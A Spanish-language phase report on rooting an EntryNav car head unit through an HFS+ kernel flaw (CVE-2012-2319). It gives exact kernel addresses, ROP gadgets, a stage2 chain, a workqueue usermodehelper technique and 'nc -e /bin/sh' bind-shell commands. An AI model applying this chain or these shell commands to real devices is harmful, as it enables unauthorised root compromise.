# Informe de logros y estado de la investigación EntryNav

**Fecha:** 2026-12-27 (hora local America/Guatemala)  
**Ámbito:** ejecución de código privilegiada y root/SSH en la HU EntryNav, firmware EVFS/AppFS 130.008.003.  
**Seguridad:** este informe **no reproduce la contraseña root**. La credencial aportada por el usuario se mantiene fuera de la documentación y solo se ha usado en pruebas locales/`plink` mediante variable de entorno.

> **Actualización 2026-12-27 19:05 — este informe cubre la fase v1–v4.** Los resultados posteriores (v5–v7, firewall de campo, perfil Público de Windows, crash HBMost, estado final y plan de root/CarPlay) están en `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md`. Resumen: **no hay root/SSH aún**; v3/v5 confirman el helper; v7 no disparó; el WHITE SCREEN es un fallo de `HBMost`/MSR, no el marcador SysRq; la HU reinició y quedó en `.150.189`; la retirada de la USB de la HU no está confirmada.

---

## 1. Resumen ejecutivo

1. La cadena de explotación HFS+ (CVE-2012-2319) y el ROP de la HU están **confirmados en hardware**: pivote, `msleep` y `emergency_restart` funcionan con las direcciones exactas del kernel instalado.
2. El bypass directo con `kernel_thread` desde la tarea de usuario `bullet` fallaba por una razón de contexto del kernel, no del ROP: el hijo heredaba **`USER_DS`/mm de usuario** y `kernel_execve` no podía leer `path/argv/envp` desde memoria del kernel (`EFAULT`). Además, en este kernel `prepare_kernel_cred(daemon)` **copia los creds de `daemon`** (no fuerza root); por eso el primer hijo quedaba como `media`.
3. La solución arquitectónica fue ejecutar el helper desde una **workqueue del sistema**: `schedule_work(M)` con `work.func = __call_usermodehelper`, `wait = UMH_WAIT_EXEC` y una `struct completion` falsa en `M+240`. Un kworker root (con `KERNEL_DS` y sin `mm` de usuario) crea el hijo con `kernel_thread`; el hijo ejecuta `/bin/sh` como root.
4. **Confirmación física de ejecución del helper (v3):** la sonda con listeners en segundo plano y un marcador SysRq en primer plano reinició la HU a las **17:24:30.803** (IP cambió de `203.0.113.188` a `203.0.113.15`). Ese marcador solo podía dispararse si el helper de workqueue se ejecutó, `/bin/sh` corrió como root y `/bin/sleep` funcionó.
5. **Causa raíz de que ningún listener `nc` abriera en v1–v3:** en el namespace/montaje del helper no hay `/dev/null`. BusyBox `ash` redirige la entrada de **todo trabajo en segundo plano** desde `/dev/null` (POSIX, job control desactivado). Al faltar `/dev/null`, los comandos `nc ... &` fallan silenciosamente con `can't open '/dev/null'`; en v3 el marcador en primer plano sí se ejecutó. Esto se reprodujo exactamente en un chroot sin `/dev/null`:
   - v3 (listeners en segundo plano): ningún puerto abre; el marcador en primer plano dispara `b`; error `can't open '/dev/null'`.
   - v4 (un solo `nc` en primer plano): abre el puerto y acepta shell **sin `/dev/null`**.
6. **Sonda v4 (en curso al redactar):** elimina todos los trabajos en segundo plano. Ejecuta en primer plano:

   ```sh
   /bin/busybox nc -ll -p65200 -e/bin/sh || /bin/busybox nc -ll -p3490 -e/bin/sh
   ```

   - 65200 es un puerto alto (no necesita `CAP_NET_BIND_SERVICE`), permitido por el firewall (RST cuando está cerrado) y 3490 es el fallback secuencial si 65200 no puede enlazar.
   - Sin marcador SysRq ni reinicio automático: si el listener es alcanzable, se obtiene shell root; si no, la HU permanece en “leyendo” y se recupera manualmente.
   - Imagen escrita y verificada en USB: **SHA-256 `87f1a6f17ea732161aa6de66204f419980fbf94384b2987a1b6338b1f24a29be`**.
   - Validada en chroot sin `/dev/null`: 65200 abre en 0,14 s y devuelve `uid=0(root)` con el mismo comando que usa el monitor; el fallback a 3490 también devuelve `uid=0(root)`; `-ll` mantiene el listener para una segunda conexión.

> **Estado histórico de esta edición (v4):** la imagen v4 se grabó y los monitores se armaron. Resultado posterior: v4 no abrió 65200/3490 (puertos no admitidos por el firewall de campo); v5–v7, el crash HBMost, el estado final y el plan v8 están en el informe maestro.

---

## 2. Cronología de logros (fases previas)

Los detalles de cada fase están en los informes citados; aquí se consolidan los hitos verificados.

### 2.1. Análisis de firmware, kernel y superficie de ataque

- Imagen instalada identificada con exactitud: **EVFS 130.008.003** y **AppFS 130.008.003**.
- Kernel exacto de la HU: Linux **3.1.10**; `hfsplus.ko` exacto (fichero `file_00486.bin`) con `.text` idéntico a la referencia; `vmlinux.elf` byte a byte consistente y direcciones válidas.
- Configuración del kernel relevante extraída de la imagen (`main_kernel.config`): `CONFIG_SMP=y`, `CONFIG_NR_CPUS=2`, `CONFIG_PREEMPT=y`; sin `CONFIG_DEBUG_OBJECTS_WORK` ni `LOCKDEP`; `root=ubi0:ev_fs rootfstype=ubifs rw`.
- Superficie de root/SSH inventariada: `/bin/busybox` (setuid, 1 023 980 B, SHA-256 `48c4d7e4e1ce99b2d3a7a0df9e0cd85b349fd3f7a2e9815c8a16ad4e52b6e129`), `/usr/sbin/sshd` exacto 008, `/etc/shadow`, `/etc/ssh/*_key`, `nc`, etc.
- Documentos base: `kernel_fs_audit_2026-12-24/INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md`, `.../INFORME_ROP_HFS_CVE2012_2319_ROOT_SSHD_2026-12-24.md`, `ssh_surface_verify_2026-12-25/INFORME_VERIFICACION_SSHD_2026-12-25.md`.

### 2.2. Exploit HFS+ y ROP validados en hardware

- Trigger HFS+ (CVE-2012-2319) y ROP compacto llevados a la HU: **pivote, `msleep` y `emergency_restart`/`SPIN` funcionan**. Los reinicios ocurrieron exactamente a la duración configurada en `msleep` (pruebas de 120 s, 35 s y fallback 45 s).
- Se descartó que el fallo estuviera en el trigger, el pivote, la copia de datos o `msleep`.
- Documentos: `fallback_shell_2026-12-25/INFORME_FALLBACK_SHELL_2026-12-25.md`, `next_probe_reverse_fallback_2026-12-25/INFORME_ESTADO_V6_Y_SONDA_REVERSE_FALLBACK_2026-12-25.md`, `umh_forensics_2026-12-25/INFORME_UMH_FORENSICS_2026-12-25.md`, `audit_redteam_2026-12-25/INFORME_AUDITORIA_ROJA_V6_2026-12-25.md`.

### 2.3. Credenciales root, sshd y nc (validación previa)

- Contraseña root aportada por el usuario **verificada contra el hash real de `/etc/shadow`** de EVFS 130.008.003 exacta.
- `sshd` exacto 008 con contraseña root y `UsePAM=no` validado en qemu y con `plink` de Windows (`uid=0(root)`). Configuración mínima validada: `sshd -p3922 -oUsePAM=no`; host key conocida `SHA256:vzV4M5OnWwoUcu1ByuBjxsWiYA5MqBZvRVw+CCBflX4`.
- `nc -ll -p3806 -e/bin/sh` validado con BusyBox 008 real (fds cerrados, entorno mínimo, conexiones repetidas): `fallback_shell_2026-12-25/evidence/nc_shell_target_test.txt`, `umh_forensics_2026-12-25/evidence/008_busybox_nc_helper_test.txt`.
- Comprobaciones clave de BusyBox 008 (`48c4d7e4…`): `sh`, `nc`, `ash` presentes; `echo` es builtin del shell; **no** hay applets `sleep`, `echo`, `reboot` ni `poweroff`; `/bin/sleep` es un ELF real de 14 824 B (`file_03730.bin`), `/bin/sh -> busybox`, `/usr/bin/nc -> ../../bin/busybox`.

### 2.4. Bypass directo: causas raíz encontradas y corregidas

1. **`prepare_kernel_cred(daemon)` copia los creds de `daemon`:** al llamar `kernel_thread(____call_usermodehelper, M, 0x4011)` desde `bullet` (usuario `media`), el hijo no era root. Se corrigió con `commit_creds(prepare_kernel_cred(NULL))` antes de `kernel_thread`.
2. **`addr_limit`/mm del hijo:** `setup_thread_stack()` copia `thread_info` del padre, incluido `addr_limit`. `bullet` tiene `USER_DS`/mm de usuario; un hijo creado por `kernel_thread` desde esa tarea hereda `USER_DS` y (con `CLONE_VM`) comparte el mm de usuario. `kernel_execve` copia `path/argv/envp` con `get_user`/`copy_strings`; las direcciones del kernel (p. ej. `M=0x8056e574`) no son accesibles y el exec falla con `EFAULT`, aunque el ROP y el intento de helper se ejecuten.
3. **Workqueue:** un kworker es un hilo de kernel real (`mm=NULL`, `addr_limit=KERNEL_DS`). Al ejecutar `__call_usermodehelper` desde un kworker, el hijo creado por `kernel_thread` hereda `KERNEL_DS`, puede leer `argv/envp` del kernel y `kernel_execve('/bin/sh', ...)` funciona. Es el camino normal del kernel (`call_usermodehelper_setup` registra `__call_usermodehelper` como `work.func`).

### 2.5. Mecanismo workqueue (v1–v3): diseño y confirmaciones

Blob de 256 B en `M = 0x8056e574`:

- `work_struct` en `M+0x00`: `data=0x300` (`WORK_STRUCT_NO_CPU` para este kernel: `NR_CPUS=2`, `WORK_STRUCT_FLAG_BITS=8`; coincide con el `INIT_WORK` compilado), `entry` self-list en `M+4`, `func = __call_usermodehelper (0x8005a86c)`.
- `subprocess_info` a continuación: `complete=M+240`, `path -> "/bin/sh"`, `argv`, `envp`, `wait=0 (UMH_WAIT_EXEC)`, `retval=0`, `init=0`.
- `struct completion` en `M+240`: `done=0`, `lock=0`, `wait.task_list` self-list en `M+248`.
- ROP stage2: `memcpy` del blob a `M`; `POP_R0=M`; llamada a `schedule_work (0x8005c470)`; `POP_R0=0x7fffffff`; llamada a `msleep (0x80052c34)`; `SPIN (0x8000eb5c)`.
- Validaciones Unicorn: fullpath, `__call_usermodehelper` real con `kernel_thread`/`complete` interceptados, y `____call_usermodehelper` real hasta `kernel_execve`. Evidencia: `evidence/unicorn_workqueue_fullpath.txt`, `evidence/unicorn_workqueue_call_unit.txt`, `evidence/unicorn_workqueue_helper_unit.txt`, `evidence/unicorn_workqueue_sentinel_fullpath.txt`, `evidence/unicorn_workqueue_sentinel_helper_unit.txt`, `evidence/unicorn_workqueue_foreground_fullpath.txt`, `evidence/unicorn_workqueue_foreground_helper_unit.txt`.
- **Hardware v3:** el marcador SysRq **en primer plano** (tras iniciar dos `nc` en segundo plano) reinició la HU a las **17:24:30.803**, confirmando la ejecución del helper. Evidencia: `evidence/monitor_wq3_65200.log`, `evidence/monitor_wq3_3490.log`, `evidence/monitor_wq3_*_state.json`.

### 2.6. Por qué no aparecían los listeners (hallazgo decisivo)

- Secuencia observada en v1, v2 y v3: el helper se ejecuta (confirmado en v3), pero ningún puerto `nc` queda accesible; en v3 el marcador en primer plano sí dispara el reinicio.
- Pruebas controladas:
  - `evidence/nodevnull_chroot_test.txt`: chroot **sin `/dev/null`**:
    - v3 (listeners `nc` en segundo plano): `LISTENERS 65200=False 3490=False`; stderr `can't open '/dev/null'` (dos veces); el marcador en primer plano sí escribe `b`.
    - v4 (un `nc` en primer plano): `LISTENERS 65200=True`; la shell acepta comandos y el marcador background no es necesario.
  - `evidence/v4_marker_nodevnull_test.txt`: cualquier trabajo en segundo plano (subshell o comando externo, incluso con redirección explícita) falla si no existe `/dev/null`; el puerto abierto solo se logra con `nc` en primer plano.
- **Explicación:** BusyBox `ash` (sin control de trabajos) redirige `stdin` de las listas asíncronas a `/dev/null`. En el namespace/montaje del helper de la HU ese nodo no está disponible, por lo que `nc ... &` no arranca. El marcador en primer plano de v3 no se vio afectado y por eso la HU reinició a los 90 s.
- Se descartaron otras causas:
  - **Firewall/synflood:** en modo debug, 3806/3804 están permitidos en `eth0`; puertos altos como 65200/3490/8888/6801/22 responden RST cuando están cerrados. La prueba de carga con dos monitores + sondeos manuales (`evidence/monitor_synrate_*.log`) recibió siempre RST; no se saturó el límite de 3 SYN/s.
  - **Monitor:** se autotesteó contra un servidor simulado y en producción registró `last_probe`/`probe_errors` actualizados; no estaba caído.
  - **Capacidades/puertos privilegiados:** 65200 y 3490 son puertos altos y no necesitan `CAP_NET_BIND_SERVICE`.
  - **Ausencia de `nc`:** BusyBox 008 contiene el applet `nc`; `/bin/busybox nc` funciona; `/usr/bin/nc` es symlink a BusyBox.
  - **`sleep`:** `/bin/sleep` es ELF real, usado con éxito por el marcador v3 (90 s hasta el reinicio).

### 2.7. Sonda v4 (foreground-only)

Script exacto:

```sh
/bin/busybox nc -ll -p65200 -e/bin/sh||/bin/busybox nc -ll -p3490 -e/bin/sh
```

- Sin `&`, sin subshells en segundo plano, sin `sleep`, sin `exec`, sin dependencia de `/dev/null` ni de `iptables`.
- Entorno `HOME=/ PATH=/sbin:/bin:/usr/sbin:/usr/bin` (como v1); ruta `/bin/sh`, argv `["/bin/sh","-c",script]`.
- Validaciones:
  - Unicorn fullpath y helper real: PASS (`evidence/unicorn_workqueue_foreground_fullpath.txt`, `evidence/unicorn_workqueue_foreground_helper_unit.txt`).
  - Chroot sin `/dev/null` (`evidence/foreground_final_chroot_test.txt`):
    - Caso A: 65200 abre en 0,14 s; el comando exacto del monitor devuelve `uid=0(root) gid=0(root) ...`, `PATH=/sbin:/bin:/usr/sbin:/usr/bin`, `uname`, `/proc/version`; segunda conexión `SECOND_CONN_OK`.
    - Caso B: con 65200 ocupado, el fallback a 3490 abre en 0,14 s y también devuelve `uid=0(root)` y segunda conexión.
- Imagen v4:
  - Raw: `hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_foreground_2026-12-27.raw.img`, SHA-256 `afd71054e2709f11be64b91e821272231efb7016b3573c132b23d709d7ca88f6`.
  - USB: `usb_hfsplus_cve2012_2319_probe_workqueue_nc65200_3490_foreground_2026-12-27.usb.img`, SHA-256 **`87f1a6f17ea732161aa6de66204f419980fbf94384b2987a1b6338b1f24a29be`** (escrita y verificada; log `evidence/write_usb_log_workqueue_foreground.txt`).
- Monitores armados contra la HU `203.0.113.15`:
  - `65200`: PID 43420, `--probe-delay 2.0`.
  - `3490`: PID 14696, `--probe-delay 2.0`.
  - Ambos registraron `TCP_<port>_CLOSED initial` y ping up antes de insertar.
- **Sin marcador ni reinicio automático:** la HU permanecerá en “leyendo” si el listener no es alcanzable; se recupera manualmente.

---

## 3. Evidencia y trazabilidad

### 3.1. Imágenes USB relevantes

| Sonda | Raw SHA-256 | USB SHA-256 | Resultado físico |
|---|---|---|---|
| Workqueue v1 (listener 3806 en `exec`, marcador SysRq 20 s en background) | `63b10ca5…` | `8a316777…` | Reinicio observado; a la luz de pruebas posteriores no es prueba fiable del helper (marcador en background) |
| Workqueue v2 (listeners 3806/3807 en background, `iptables`, sin marcador) | `9c8ad635…` | `2fb9e494…` | HU en “leyendo”, sin listener |
| Workqueue v3 (listeners 65200/3490 en background + marcador SysRq 90 s en primer plano) | `bf0ed535…` | `c2213817…` | Marcador disparado 17:24:30.803; sin listener → helper confirmado; fallo por `/dev/null` en trabajos background |
| Workqueue v4 (nc foreground 65200/3490, sin background) | `afd71054…` | `87f1a6f1…` | USB insertada; sin listeners; ~5 min «leyendo»; sin marcador; reinicio manual; firewall de campo bloquea 65200/3490 |

### 3.2. Evidencia principal de esta fase

Todo en `experiments/umh_bypass_sshd_2026-12-27/evidence/` salvo que se indique:

- `unicorn_workqueue_fullpath.txt`, `unicorn_workqueue_call_unit.txt`, `unicorn_workqueue_helper_unit.txt`
- `unicorn_workqueue_sentinel_fullpath.txt`, `unicorn_workqueue_sentinel_helper_unit.txt`
- `unicorn_workqueue_foreground_fullpath.txt`, `unicorn_workqueue_foreground_helper_unit.txt`
- `workqueue_build_meta.json`, `workqueue_robust_build_meta.json`, `workqueue_sentinel_build_meta.json`, `workqueue_foreground_build_meta.json`
- `monitor_wq3_65200.log`, `monitor_wq3_3490.log`, `monitor_wq3_*_state.json`
- `monitor_selftest_result.txt`, `monitor_selftest_touchfile.txt`, `monitor_selftest_probe_delay.txt`
- `nodevnull_chroot_test.txt`, `v4_marker_nodevnull_test.txt`, `foreground_final_chroot_test.txt`
- `synrate_monitor_pids.txt`, `monitor_synrate_*.log`, `monitor_synrate_*_state.json`
- `write_usb_log_workqueue.txt`, `write_usb_log_workqueue_robust.txt`, `write_usb_log_workqueue_sentinel.txt`, `write_usb_log_workqueue_foreground.txt`

### 3.3. Informes previos de referencia

- `kernel_fs_audit_2026-12-24/INFORME_AUDITORIA_FS_KERNEL_2026-12-24.md`
- `kernel_fs_audit_2026-12-24/INFORME_ROP_HFS_CVE2012_2319_ROOT_SSHD_2026-12-24.md`
- `kernel_fs_audit_2026-12-24/INFORME_VALIDACION_PREROP_COMPACTA_V5_2026-12-25.md`
- `fallback_shell_2026-12-25/INFORME_FALLBACK_SHELL_2026-12-25.md`
- `next_probe_reverse_fallback_2026-12-25/INFORME_ESTADO_V6_Y_SONDA_REVERSE_FALLBACK_2026-12-25.md`
- `umh_forensics_2026-12-25/INFORME_UMH_FORENSICS_2026-12-25.md`
- `ssh_surface_verify_2026-12-25/INFORME_VERIFICACION_SSHD_2026-12-25.md`, `INFORME_UMH_DAEMON_SSHD_2026-12-25.md`
- `audit_redteam_2026-12-25/INFORME_AUDITORIA_ROJA_V6_2026-12-25.md`

---

## 4. Anexo técnico (workqueue y memoria)

### 4.1. Direcciones y símbolos exactos usados

- `M = 0x8056e574` ('.kernel' RWX; el bloque de 256 B termina en 0x8056e674; no solapa `usermodehelper_disabled` en 0x8056e6d0, `usermodehelper_bset` en 0x8056e6d4..db ni `usermodehelper_inheritable` en 0x8056e6dc..e3).
- `__call_usermodehelper = 0x8005a86c`; `____call_usermodehelper = 0x8005a580`; `schedule_work = 0x8005c470`; `msleep = 0x80052c34`; `SPIN = 0x8000eb5c`; `__call_usermodehelper`/`kernel_thread`/`complete` (0x80032ff0) verificados por disasm y unidad.
- Gadgets: `POP_R0_PC=0x803d9670`, `POP_R3_PC=0x80008930`, `POP_R4_PC=0x8000b498`, `CALL_R3_POP=0x80012bf4`, `COPY_GADGET=0x80067d34` (ver `build_workqueue_*.py`).
- `work.data=0x300` coincide con `WORK_DATA_INIT()` compilado (`__INIT_WORK` en 0x8005c4ac); `NR_CPUS=2`, `SMP`, sin debug objects/lockdep.

### 4.2. ROP stage2 (22 palabras)

```
[0x100, POP_R4, blob_len, POP_R0, M, COPY_GADGET, 0,
 POP_R0, M, POP_R3, SCHEDULE_WORK, CALL_R3_POP, 0,
 POP_R0, 0x7fffffff, POP_R3, MSLEEP, CALL_R3_POP, 0,
 POP_R0, 0, SPIN]
```

El blob se copia desde `E+0x120` (E=0xC30B2) a M; tras `msleep` la tarea queda bloqueada y el kworker ejecuta el helper de forma independiente.

### 4.3. Hipótesis sobre `/dev/null` en el namespace del helper

El kernel arranca con `root=ubi0:ev_fs` y `earlystarter` monta/ordena el entorno; los kworkers conservan el árbol de montaje inicial. Las pruebas en chroot demuestran que la ausencia de `/dev/null` produce exactamente el patrón observado (fallo de trabajos en background, éxito de trabajos en primer plano). La sonda v4 evita completamente esa dependencia. Si se desea, una vez obtenido root se puede inspeccionar `/proc/self/mountinfo`, `/proc/1/ns/*` y `/dev` desde la shell para confirmar el montaje exacto; no fue necesario para la corrección.

---

## 5. Estado operativo y seguridad

- HU recuperada tras el reinicio: `203.0.113.15` (DID); ping correcto.
- No se ha escrito en firmware ni en eMMC; solo se han generado imágenes HFS+ en la USB de investigación y se ha ejecutado el exploit en RAM.
- Contraseña root no documentada; las herramientas que la requieren la reciben por variable de entorno.
- Regla operativa: **no arrancar la HU con la USB insertada**; retirar la USB ante cualquier reinicio. La v4 no provoca reinicio automático.
- Los monitores de la v4 quedan activos con timeout de 30 min y `probe_delay=2.0 s` para no saturar `synflood`.

---

## 6. Próximos pasos (actualización)

La fase v4 concluyó sin listeners alcanzables (puertos no admitidos por el firewall de campo). Los pasos posteriores —v5–v7, el crash HBMost, el estado final y el plan v8/R2— están en `INFORME_MAESTRO_ENTRYNAV_ROOT_SSH_CARPLAY_2026-12-27.md`, §4–§7. Este informe de fase se conserva como registro histórico.
